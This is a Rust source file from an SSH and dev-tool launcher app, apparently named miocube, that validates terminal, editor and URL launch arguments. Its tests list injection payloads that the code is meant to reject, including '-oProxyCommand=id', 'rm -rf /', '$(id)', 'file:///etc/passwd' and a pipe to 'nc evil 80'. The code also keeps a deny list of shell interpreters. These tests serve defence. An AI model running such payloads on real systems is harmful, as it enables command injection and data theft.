//! Launches the user's native system terminal with `miocube ssh <peer> [--workspace <name>]`,
//! launches customizable secondary dev tools (VS Code / Cursor / Zed / Windsurf / custom template),
//! opens verified `http(s)://` URLs in the system default browser, or copies commands cleanly
//! when `copy_only` is selected or no native binary is installed.

#[cfg(any(windows, all(unix, not(target_os = "android"))))]
use std::process::Command;

use crate::ui_preferences::DevSecondaryLauncher;

pub const TERMINAL_APP_OPTIONS: [(&str, &str); 5] = [
    ("system", "系统默认终端"),
    ("wt", "Windows Terminal"),
    ("ghostty", "Ghostty"),
    ("wezterm", "WezTerm"),
    ("copy_only", "仅复制命令"),
];

pub fn terminal_app_label(app: &str) -> &'static str {
    TERMINAL_APP_OPTIONS
        .iter()
        .find(|(key, _)| *key == app)
        .map(|(_, label)| *label)
        .unwrap_or("系统默认终端")
}

fn is_valid_terminal_arg(raw: &str) -> bool {
    let trimmed = raw.trim();
    !trimmed.is_empty() && !trimmed.starts_with('-') && !trimmed.chars().any(char::is_control)
}

/// Format the real CLI command documented in `docs/specs/services/terminal.md`.
pub fn ssh_command_string(peer: &str, workspace: Option<&str>) -> String {
    let peer_trimmed = peer.trim();
    if !is_valid_terminal_arg(peer_trimmed) {
        return String::new();
    }
    let peer_tok = sanitize_token(peer_trimmed);
    match workspace.map(str::trim).filter(|w| !w.is_empty()) {
        Some(ws) => {
            if !is_valid_terminal_arg(ws) {
                return String::new();
            }
            format!("miocube ssh {peer_tok} --workspace {}", sanitize_token(ws))
        }
        None => format!("miocube ssh {peer_tok}"),
    }
}

fn sanitize_token(raw: &str) -> String {
    let trimmed: String = raw.trim().chars().filter(|c| !c.is_control()).collect();
    if trimmed.is_empty() {
        return String::new();
    }
    if !trimmed.starts_with('-')
        && trimmed
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | ':'))
    {
        trimmed
    } else if !trimmed.starts_with('-')
        && trimmed
            .chars()
            .all(|c| c.is_alphanumeric() || matches!(c, ' ' | '-' | '_' | '.' | ':'))
    {
        format!("\"{trimmed}\"")
    } else {
        // POSIX single-quote escaping prevents `$(...)`, backticks, `$VAR`, and
        // shell metacharacter expansion in POSIX shells and PowerShell.
        let escaped = trimmed.replace('\'', "'\\''");
        format!("'{escaped}'")
    }
}

pub enum LaunchOutcome {
    Launched(String),
    Copied(String),
    Failed(String),
}

pub fn launch_or_copy(peer: &str, workspace: Option<&str>, preferred_app: &str) -> LaunchOutcome {
    let peer_trimmed = peer.trim();
    if !is_valid_terminal_arg(peer_trimmed) {
        return LaunchOutcome::Failed("无效的终端目标设备名".into());
    }
    let ws_trimmed = workspace.map(str::trim).filter(|w| !w.is_empty());
    if let Some(ws) = ws_trimmed
        && !is_valid_terminal_arg(ws)
    {
        return LaunchOutcome::Failed("无效的终端会话名称".into());
    }

    let command_text = ssh_command_string(peer_trimmed, ws_trimmed);
    if preferred_app == "copy_only" {
        let _ = nsh_core::element::set_clipboard_text(command_text.clone());
        return LaunchOutcome::Copied(command_text);
    }

    let mut args = vec!["ssh".to_owned(), peer_trimmed.to_owned()];
    if let Some(ws) = ws_trimmed {
        args.push("--workspace".to_owned());
        args.push(ws.to_owned());
    }

    #[cfg(windows)]
    {
        let mut candidates: Vec<(&str, Vec<String>)> = Vec::new();
        let miocube_bin = "miocube".to_owned();
        match preferred_app {
            "wt" => {
                let mut wt = vec!["new-tab".to_owned(), "--".to_owned(), miocube_bin.clone()];
                wt.extend(args.clone());
                candidates.push(("wt.exe", wt));
            }
            "wezterm" => {
                let mut wz = vec!["start".to_owned(), "--".to_owned(), miocube_bin.clone()];
                wz.extend(args.clone());
                candidates.push(("wezterm-gui.exe", wz));
            }
            "ghostty" => {
                let mut gh = vec!["-e".to_owned(), miocube_bin.clone()];
                gh.extend(args.clone());
                candidates.push(("ghostty.exe", gh));
            }
            _ => {}
        }
        let mut wt_fallback = vec!["new-tab".to_owned(), "--".to_owned(), miocube_bin.clone()];
        wt_fallback.extend(args.clone());
        candidates.push(("wt.exe", wt_fallback));
        candidates.push(("miocube", args.clone()));

        for (program, argv) in candidates {
            if Command::new(program).args(&argv).spawn().is_ok() {
                return LaunchOutcome::Launched(command_text);
            }
        }
        let _ = nsh_core::element::set_clipboard_text(command_text.clone());
        return LaunchOutcome::Failed(format!("未能直接拉起终端，已复制命令：{command_text}"));
    }

    #[cfg(all(unix, not(target_os = "android")))]
    {
        let mut candidates: Vec<(&str, Vec<String>)> = Vec::new();
        let miocube_bin = "miocube".to_owned();
        match preferred_app {
            "ghostty" => {
                let mut gh = vec!["-e".to_owned(), miocube_bin.clone()];
                gh.extend(args.clone());
                candidates.push(("ghostty", gh));
            }
            "wezterm" => {
                let mut wz = vec!["start".to_owned(), "--".to_owned(), miocube_bin.clone()];
                wz.extend(args.clone());
                candidates.push(("wezterm", wz));
            }
            _ => {}
        }
        for term in ["x-terminal-emulator", "gnome-terminal", "konsole", "xterm"] {
            let mut argv = vec!["-e".to_owned(), miocube_bin.clone()];
            argv.extend(args.clone());
            candidates.push((term, argv));
        }
        for (program, argv) in candidates {
            if Command::new(program).args(&argv).spawn().is_ok() {
                return LaunchOutcome::Launched(command_text);
            }
        }
        let _ = nsh_core::element::set_clipboard_text(command_text.clone());
        return LaunchOutcome::Copied(command_text);
    }

    #[cfg(not(any(windows, all(unix, not(target_os = "android")))))]
    {
        let _ = args;
        let _ = nsh_core::element::set_clipboard_text(command_text.clone());
        LaunchOutcome::Copied(command_text)
    }
}

fn is_safe_http_url(url: &str) -> bool {
    let Some(rest) = url
        .strip_prefix("http://")
        .or_else(|| url.strip_prefix("https://"))
    else {
        return false;
    };
    !rest.is_empty()
        && !rest.starts_with('/')
        && !rest.starts_with('?')
        && !rest.starts_with('#')
        && !url
            .chars()
            .any(|c| c.is_whitespace() || c.is_control() || matches!(c, '"' | '\'' | '\\' | '`'))
}

fn is_safe_ssh_host(host: &str) -> bool {
    !host.is_empty()
        && !host.starts_with('-')
        && !host.starts_with('@')
        && !host.ends_with('@')
        && host.chars().filter(|&c| c == '@').count() <= 1
        && host
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | ':' | '_' | '-' | '@'))
}

fn contains_shell_metachar(value: &str) -> bool {
    value.chars().any(|c| {
        c.is_control()
            || matches!(
                c,
                ';' | '|' | '&' | '`' | '$' | '(' | ')' | '<' | '>' | '\n' | '\r' | '\0'
            )
    })
}

fn is_forbidden_shell_binary(program: &str) -> bool {
    let base = program
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(program)
        .to_ascii_lowercase();
    matches!(
        base.as_str(),
        "sh" | "bash"
            | "zsh"
            | "dash"
            | "fish"
            | "ksh"
            | "csh"
            | "tcsh"
            | "cmd"
            | "cmd.exe"
            | "powershell"
            | "powershell.exe"
            | "pwsh"
            | "pwsh.exe"
            | "wscript"
            | "wscript.exe"
            | "cscript"
            | "cscript.exe"
    )
}

/// Safely splits a custom launcher command template into argv tokens without invoking a shell.
/// Rejects unbalanced quotes, control characters, and shell metacharacters.
fn split_safe_argv(template: &str) -> Result<Vec<String>, &'static str> {
    let trimmed = template.trim();
    if trimmed.is_empty() {
        return Err("自定义启动模板不能为空");
    }
    if contains_shell_metachar(trimmed) {
        return Err("自定义启动模板包含不允许的 shell 元字符或控制字符");
    }
    let mut tokens = Vec::new();
    let mut current = String::new();
    let mut in_single = false;
    let mut in_double = false;
    let mut has_token = false;

    for ch in trimmed.chars() {
        if in_single {
            if ch == '\'' {
                in_single = false;
            } else {
                current.push(ch);
            }
        } else if in_double {
            if ch == '"' {
                in_double = false;
            } else {
                current.push(ch);
            }
        } else if ch == '\'' {
            in_single = true;
            has_token = true;
        } else if ch == '"' {
            in_double = true;
            has_token = true;
        } else if ch.is_whitespace() {
            if has_token {
                tokens.push(std::mem::take(&mut current));
                has_token = false;
            }
        } else {
            current.push(ch);
            has_token = true;
        }
    }

    if in_single || in_double {
        return Err("自定义启动模板存在未闭合的引号");
    }
    if has_token {
        tokens.push(current);
    }
    if tokens.is_empty() || tokens[0].trim().is_empty() {
        return Err("自定义启动模板缺少可执行程序名");
    }
    Ok(tokens)
}

fn validate_template_placeholders(tokens: &[String]) -> Result<(), String> {
    for tok in tokens {
        let mut open_idx: Option<usize> = None;
        for (idx, ch) in tok.char_indices() {
            match ch {
                '{' => {
                    if open_idx.is_some() {
                        return Err(
                            "自定义启动模板包含无效占位符（仅支持 {host}、{peer}、{port}）"
                                .to_owned(),
                        );
                    }
                    open_idx = Some(idx);
                }
                '}' => {
                    let Some(start) = open_idx.take() else {
                        return Err(
                            "自定义启动模板包含无效占位符（仅支持 {host}、{peer}、{port}）"
                                .to_owned(),
                        );
                    };
                    let placeholder = &tok[start..=idx];
                    if !matches!(placeholder, "{host}" | "{peer}" | "{port}") {
                        return Err(format!(
                            "不支持的占位符 {placeholder}，仅支持 {{host}}、{{peer}}、{{port}}"
                        ));
                    }
                }
                _ => {}
            }
        }
        if open_idx.is_some() {
            return Err(
                "自定义启动模板包含未闭合的占位符（仅支持 {host}、{peer}、{port}）".to_owned(),
            );
        }
    }
    Ok(())
}

/// Validates a user-provided custom secondary launcher command template before saving.
pub(crate) fn validate_custom_secondary_template(template: &str) -> Result<(), String> {
    let raw_tokens = split_safe_argv(template).map_err(str::to_owned)?;
    validate_template_placeholders(&raw_tokens)?;
    let program = raw_tokens[0]
        .replace("{port}", "2222")
        .replace("{peer}", "peer")
        .replace("{host}", "peer");
    if program.is_empty()
        || program.starts_with('-')
        || is_forbidden_shell_binary(&program)
        || contains_shell_metachar(&program)
    {
        return Err("自定义启动模板不允许直接调用系统 shell 解释器或空程序名".to_owned());
    }
    Ok(())
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct SecondaryInvocation {
    programs: Vec<String>,
    args: Vec<String>,
    display_command: String,
}

fn format_display_command(program: &str, args: &[String]) -> String {
    let mut parts = Vec::with_capacity(args.len() + 1);
    parts.push(sanitize_token(program));
    for arg in args {
        if arg
            .chars()
            .all(|c| !c.is_whitespace() && !matches!(c, '"' | '\''))
        {
            parts.push(arg.clone());
        } else {
            parts.push(sanitize_token(arg));
        }
    }
    parts.join(" ")
}

fn build_secondary_invocation(
    launcher: &DevSecondaryLauncher,
    peer_name: &str,
    ssh_local_port: Option<u16>,
) -> Result<SecondaryInvocation, String> {
    let port = ssh_local_port.filter(|&p| p > 0);
    let peer = peer_name.trim();

    match launcher {
        DevSecondaryLauncher::Hidden => Err("第二快捷启动器已隐藏".to_owned()),
        DevSecondaryLauncher::VsCode
        | DevSecondaryLauncher::Cursor
        | DevSecondaryLauncher::Zed
        | DevSecondaryLauncher::Windsurf => {
            let ssh_authority = if let Some(p) = port {
                format!("127.0.0.1:{p}")
            } else {
                if !is_safe_ssh_host(peer) {
                    return Err("目标主机名无效，无法构建远程连接参数".to_owned());
                }
                peer.to_owned()
            };

            let (display_bin, programs, args) = match launcher {
                DevSecondaryLauncher::VsCode => (
                    "code",
                    if cfg!(windows) {
                        vec!["code.cmd".into(), "code.exe".into(), "code".into()]
                    } else {
                        vec!["code".into()]
                    },
                    vec![
                        "--remote".to_owned(),
                        format!("ssh-remote+{ssh_authority}"),
                        "~".to_owned(),
                    ],
                ),
                DevSecondaryLauncher::Cursor => (
                    "cursor",
                    if cfg!(windows) {
                        vec!["cursor.cmd".into(), "cursor.exe".into(), "cursor".into()]
                    } else {
                        vec!["cursor".into()]
                    },
                    vec![
                        "--remote".to_owned(),
                        format!("ssh-remote+{ssh_authority}"),
                        "~".to_owned(),
                    ],
                ),
                DevSecondaryLauncher::Zed => (
                    "zed",
                    if cfg!(windows) {
                        vec!["zed.exe".into(), "zed".into()]
                    } else {
                        vec!["zed".into()]
                    },
                    vec![format!("ssh://{ssh_authority}/~")],
                ),
                DevSecondaryLauncher::Windsurf => (
                    "windsurf",
                    if cfg!(windows) {
                        vec![
                            "windsurf.cmd".into(),
                            "windsurf.exe".into(),
                            "windsurf".into(),
                        ]
                    } else {
                        vec!["windsurf".into()]
                    },
                    vec![
                        "--remote".to_owned(),
                        format!("ssh-remote+{ssh_authority}"),
                        "~".to_owned(),
                    ],
                ),
                _ => unreachable!(),
            };
            let display_command = format_display_command(display_bin, &args);
            Ok(SecondaryInvocation {
                programs,
                args,
                display_command,
            })
        }
        DevSecondaryLauncher::Custom { template, .. } => {
            let raw_tokens = split_safe_argv(template).map_err(str::to_owned)?;
            validate_template_placeholders(&raw_tokens)?;
            let needs_port = raw_tokens.iter().any(|t| t.contains("{port}"));
            let needs_peer = raw_tokens
                .iter()
                .any(|t| t.contains("{peer}") || t.contains("{host}"));

            let port_str = if needs_port {
                let Some(p) = port else {
                    return Err("自定义命令需要本地 SSH 端口（{port}），请先允许或建立 :22 转发".to_owned());
                };
                p.to_string()
            } else {
                String::new()
            };

            if needs_peer && !is_safe_ssh_host(peer) {
                return Err("目标设备名包含不安全字符，无法安全代入自定义启动模板".to_owned());
            }

            let mut expanded = Vec::with_capacity(raw_tokens.len());
            for tok in raw_tokens {
                let replaced = tok
                    .replace("{port}", &port_str)
                    .replace("{peer}", peer)
                    .replace("{host}", peer);
                if contains_shell_metachar(&replaced) {
                    return Err("展开后的命令参数包含不允许的字符".to_owned());
                }
                expanded.push(replaced);
            }

            let program = expanded[0].clone();
            if program.is_empty() || program.starts_with('-') || is_forbidden_shell_binary(&program)
            {
                return Err("自定义启动模板不允许直接调用系统 shell 解释器或空程序名".to_owned());
            }
            let args = expanded[1..].to_vec();
            let display_command = format_display_command(&program, &args);
            Ok(SecondaryInvocation {
                programs: vec![program],
                args,
                display_command,
            })
        }
    }
}

/// Launches the configured secondary developer tool (VS Code, Cursor, Zed, Windsurf,
/// or a validated custom command template) against `peer_name` / `ssh_local_port`,
/// falling back cleanly to copying the command when the binary is unavailable.
pub fn launch_secondary_tool(
    launcher: &DevSecondaryLauncher,
    peer_name: &str,
    ssh_local_port: Option<u16>,
) -> LaunchOutcome {
    let invocation = match build_secondary_invocation(launcher, peer_name, ssh_local_port) {
        Ok(inv) => inv,
        Err(msg) => return LaunchOutcome::Failed(msg),
    };

    #[cfg(any(windows, all(unix, not(target_os = "android"))))]
    {
        for program in &invocation.programs {
            if Command::new(program)
                .args(&invocation.args)
                .spawn()
                .is_ok()
            {
                return LaunchOutcome::Launched(invocation.display_command);
            }
        }
        let _ = nsh_core::element::set_clipboard_text(invocation.display_command.clone());
        LaunchOutcome::Copied(invocation.display_command)
    }

    #[cfg(not(any(windows, all(unix, not(target_os = "android")))))]
    {
        let _ = nsh_core::element::set_clipboard_text(invocation.display_command.clone());
        LaunchOutcome::Copied(invocation.display_command)
    }
}

/// Opens a validated `http://` or `https://` URL in the OS default browser (zero WebView).
/// Returns `true` if the OS handoff succeeded, `false` otherwise.
pub fn open_external_url(url: &str) -> bool {
    let url = url.trim();
    if !is_safe_http_url(url) {
        return false;
    }

    #[cfg(windows)]
    {
        // Use rundll32 FileProtocolHandler / explorer.exe directly (never `cmd /C start`)
        // so query strings containing `&` (e.g. `/_miocube_auth?t=...&next=...`) are never
        // split by the Windows shell.
        Command::new("rundll32.exe")
            .args(["url.dll,FileProtocolHandler", url])
            .spawn()
            .is_ok()
            || Command::new("explorer.exe").arg(url).spawn().is_ok()
    }

    #[cfg(target_os = "macos")]
    {
        Command::new("open").arg(url).spawn().is_ok()
    }

    #[cfg(all(unix, not(target_os = "macos"), not(target_os = "android")))]
    {
        Command::new("xdg-open").arg(url).spawn().is_ok()
    }

    #[cfg(target_os = "android")]
    {
        crate::android_bridge::open_browser_url(url)
    }

    #[cfg(not(any(windows, unix)))]
    {
        false
    }
}

pub fn open_http_url_or_copy(url: &str) -> LaunchOutcome {
    let url = url.trim();
    if !is_safe_http_url(url) {
        return LaunchOutcome::Failed("无效的访问链接".into());
    }

    if open_external_url(url) {
        return LaunchOutcome::Launched(url.to_owned());
    }
    let _ = nsh_core::element::set_clipboard_text(url.to_owned());
    LaunchOutcome::Copied(url.to_owned())
}

pub fn launch_system_ssh_or_copy(host: &str, preferred_app: &str) -> LaunchOutcome {
    let host = host.trim();
    if !is_safe_ssh_host(host) {
        return LaunchOutcome::Failed("无效的 SSH 目标主机".into());
    }

    let command_text = format!("ssh {host}");
    if preferred_app == "copy_only" {
        let _ = nsh_core::element::set_clipboard_text(command_text.clone());
        return LaunchOutcome::Copied(command_text);
    }

    #[cfg(windows)]
    {
        let mut candidates: Vec<(&str, Vec<String>)> = Vec::new();
        match preferred_app {
            "wt" => {
                candidates.push((
                    "wt.exe",
                    vec![
                        "new-tab".to_owned(),
                        "--".to_owned(),
                        "ssh".to_owned(),
                        host.to_owned(),
                    ],
                ));
            }
            "wezterm" => {
                candidates.push((
                    "wezterm-gui.exe",
                    vec![
                        "start".to_owned(),
                        "--".to_owned(),
                        "ssh".to_owned(),
                        host.to_owned(),
                    ],
                ));
            }
            "ghostty" => {
                candidates.push((
                    "ghostty.exe",
                    vec!["-e".to_owned(), "ssh".to_owned(), host.to_owned()],
                ));
            }
            _ => {}
        }
        candidates.push((
            "wt.exe",
            vec![
                "new-tab".to_owned(),
                "--".to_owned(),
                "ssh".to_owned(),
                host.to_owned(),
            ],
        ));
        candidates.push(("cmd.exe", vec!["/K".to_owned(), command_text.clone()]));
        for (program, argv) in candidates {
            if Command::new(program).args(&argv).spawn().is_ok() {
                return LaunchOutcome::Launched(command_text);
            }
        }
        let _ = nsh_core::element::set_clipboard_text(command_text.clone());
        LaunchOutcome::Copied(command_text)
    }

    #[cfg(all(unix, not(target_os = "android")))]
    {
        let mut candidates: Vec<(&str, Vec<String>)> = Vec::new();
        match preferred_app {
            "ghostty" => {
                candidates.push((
                    "ghostty",
                    vec!["-e".to_owned(), "ssh".to_owned(), host.to_owned()],
                ));
            }
            "wezterm" => {
                candidates.push((
                    "wezterm",
                    vec![
                        "start".to_owned(),
                        "--".to_owned(),
                        "ssh".to_owned(),
                        host.to_owned(),
                    ],
                ));
            }
            _ => {}
        }
        for term in ["x-terminal-emulator", "gnome-terminal", "konsole", "xterm"] {
            candidates.push((
                term,
                vec!["-e".to_owned(), "ssh".to_owned(), host.to_owned()],
            ));
        }
        for (program, argv) in candidates {
            if Command::new(program).args(&argv).spawn().is_ok() {
                return LaunchOutcome::Launched(command_text);
            }
        }
        let _ = nsh_core::element::set_clipboard_text(command_text.clone());
        LaunchOutcome::Copied(command_text)
    }

    #[cfg(not(any(windows, all(unix, not(target_os = "android")))))]
    {
        let _ = nsh_core::element::set_clipboard_text(command_text.clone());
        LaunchOutcome::Copied(command_text)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn formats_default_and_named_workspace_commands() {
        assert_eq!(ssh_command_string("u22sz", None), "miocube ssh u22sz");
        assert_eq!(
            ssh_command_string("u22sz", Some("dev")),
            "miocube ssh u22sz --workspace dev"
        );
        assert_eq!(
            ssh_command_string("u22sz", Some("   ")),
            "miocube ssh u22sz"
        );
    }

    #[test]
    fn validates_http_urls_and_system_ssh_hosts() {
        assert!(is_safe_http_url("http://192.168.10.10:8080/ui"));
        assert!(is_safe_http_url("https://[fd12::1]:443/"));
        assert!(is_safe_http_url(
            "http://127.0.0.1:41234/_miocube_auth?t=0123456789abcdef&next=/dash"
        ));
        assert!(!is_safe_http_url("javascript:alert(1)"));
        assert!(!is_safe_http_url("file:///etc/passwd"));
        assert!(!is_safe_http_url("http://"));
        assert!(!is_safe_http_url("http:///path"));
        assert!(!is_safe_http_url("http://192.168.10.10/a b"));
        assert!(!is_safe_http_url("http://192.168.10.10/\"bad\""));
        assert!(!open_external_url("file:///tmp/x"));
        assert!(!open_external_url("javascript:alert(1)"));
        assert!(matches!(
            open_http_url_or_copy("file:///tmp/x"),
            LaunchOutcome::Failed(_)
        ));

        assert!(is_safe_ssh_host("100.64.0.10"));
        assert!(is_safe_ssh_host("root@100.64.0.10"));
        assert!(is_safe_ssh_host("fd12:3456::1"));
        assert!(!is_safe_ssh_host(""));
        assert!(!is_safe_ssh_host("-oProxyCommand=id"));
        assert!(!is_safe_ssh_host("100.64.0.10; id"));
        assert!(!is_safe_ssh_host("a@b@c"));
        assert!(matches!(
            launch_system_ssh_or_copy("100.64.0.10 && id", "system"),
            LaunchOutcome::Failed(_)
        ));
    }

    #[test]
    fn builds_secondary_tool_invocations_and_blocks_injection() {
        let vs = build_secondary_invocation(&DevSecondaryLauncher::VsCode, "u22sz", Some(2222))
            .expect("vscode with port");
        assert_eq!(
            vs.display_command,
            "code --remote ssh-remote+127.0.0.1:2222 ~"
        );

        let cur = build_secondary_invocation(&DevSecondaryLauncher::Cursor, "u22sz", None)
            .expect("cursor with peer");
        assert_eq!(cur.display_command, "cursor --remote ssh-remote+u22sz ~");

        let zed = build_secondary_invocation(&DevSecondaryLauncher::Zed, "u22sz", Some(2222))
            .expect("zed with port");
        assert_eq!(zed.display_command, "zed ssh://127.0.0.1:2222/~");

        let ws = build_secondary_invocation(&DevSecondaryLauncher::Windsurf, "u22sz", Some(2222))
            .expect("windsurf with port");
        assert_eq!(
            ws.display_command,
            "windsurf --remote ssh-remote+127.0.0.1:2222 ~"
        );

        assert!(build_secondary_invocation(&DevSecondaryLauncher::Hidden, "u22sz", Some(2222)).is_err());

        let custom = DevSecondaryLauncher::Custom {
            label: "Neovim".into(),
            template: "nvim --remote-ui --server 127.0.0.1:{port} --title {peer}".into(),
        };
        let inv = build_secondary_invocation(&custom, "u22sz", Some(2222)).expect("custom ok");
        assert_eq!(inv.programs, vec!["nvim"]);
        assert_eq!(
            inv.args,
            vec![
                "--remote-ui",
                "--server",
                "127.0.0.1:2222",
                "--title",
                "u22sz"
            ]
        );

        // Missing port fails cleanly when {port} is required.
        assert!(build_secondary_invocation(&custom, "u22sz", None).is_err());

        // Injection payloads and shell binaries must be rejected.
        for bad_tpl in [
            "sh -c 'id'",
            "cmd.exe /c calc",
            "powershell -Command whoami",
            "nvim --server 127.0.0.1:{port}; rm -rf /",
            "nvim $(id)",
            "nvim `id`",
            "nvim 127.0.0.1:{port} | nc evil 80",
            "nvim 127.0.0.1:{port} && echo pwned",
            "   ",
        ] {
            let bad = DevSecondaryLauncher::Custom {
                label: "Bad".into(),
                template: bad_tpl.into(),
            };
            assert!(
                build_secondary_invocation(&bad, "u22sz", Some(2222)).is_err(),
                "expected template to be rejected: {bad_tpl}"
            );
        }

        // Unsafe peer name rejected when {peer} is substituted.
        assert!(build_secondary_invocation(&custom, "-oProxyCommand=id", Some(2222)).is_err());
        assert!(build_secondary_invocation(&custom, "u22sz; id", Some(2222)).is_err());
    }

    #[test]
    fn blocks_terminal_launch_injection_and_escapes_shell_expansion() {
        assert_eq!(ssh_command_string("-oProxyCommand=id", None), "");
        assert_eq!(ssh_command_string("u22sz", Some("-flag")), "");
        assert_eq!(ssh_command_string("u22sz\nid", None), "");
        assert_eq!(ssh_command_string("u22sz", Some("dev\r\ncalc")), "");
        assert_eq!(ssh_command_string("u22sz", Some("dev\0null")), "");

        assert!(matches!(
            launch_or_copy("-oProxyCommand=id", None, "copy_only"),
            LaunchOutcome::Failed(_)
        ));
        assert!(matches!(
            launch_or_copy("u22sz", Some("-flag"), "copy_only"),
            LaunchOutcome::Failed(_)
        ));
        assert!(matches!(
            launch_or_copy("u22sz\nid", None, "copy_only"),
            LaunchOutcome::Failed(_)
        ));

        assert_eq!(
            ssh_command_string("u22sz", Some("$(id)")),
            "miocube ssh u22sz --workspace '$(id)'"
        );
        assert_eq!(
            ssh_command_string("u22sz", Some("`id`")),
            "miocube ssh u22sz --workspace '`id`'"
        );
        assert_eq!(
            ssh_command_string("u22sz", Some("$HOME")),
            "miocube ssh u22sz --workspace '$HOME'"
        );
        assert_eq!(
            ssh_command_string("u22sz", Some("a\" & calc.exe")),
            "miocube ssh u22sz --workspace 'a\" & calc.exe'"
        );
        assert_eq!(
            ssh_command_string("my host", Some("api v2")),
            "miocube ssh \"my host\" --workspace \"api v2\""
        );
    }

    #[test]
    fn validates_custom_secondary_templates_and_rejects_unknown_placeholders() {
        assert!(validate_custom_secondary_template("ssh -p {port} 127.0.0.1").is_ok());
        assert!(validate_custom_secondary_template("wezterm ssh {host} --title {peer}").is_ok());
        assert!(validate_custom_secondary_template("").is_err());
        assert!(validate_custom_secondary_template("code \"unclosed").is_err());
        assert!(validate_custom_secondary_template("sh -c 'id'").is_err());
        assert!(validate_custom_secondary_template("nvim {port}; id").is_err());
        assert!(validate_custom_secondary_template("code {host} {workspace}").is_err());
        assert!(validate_custom_secondary_template("code {unclosed").is_err());
        assert!(validate_custom_secondary_template("code stray}").is_err());
    }
}
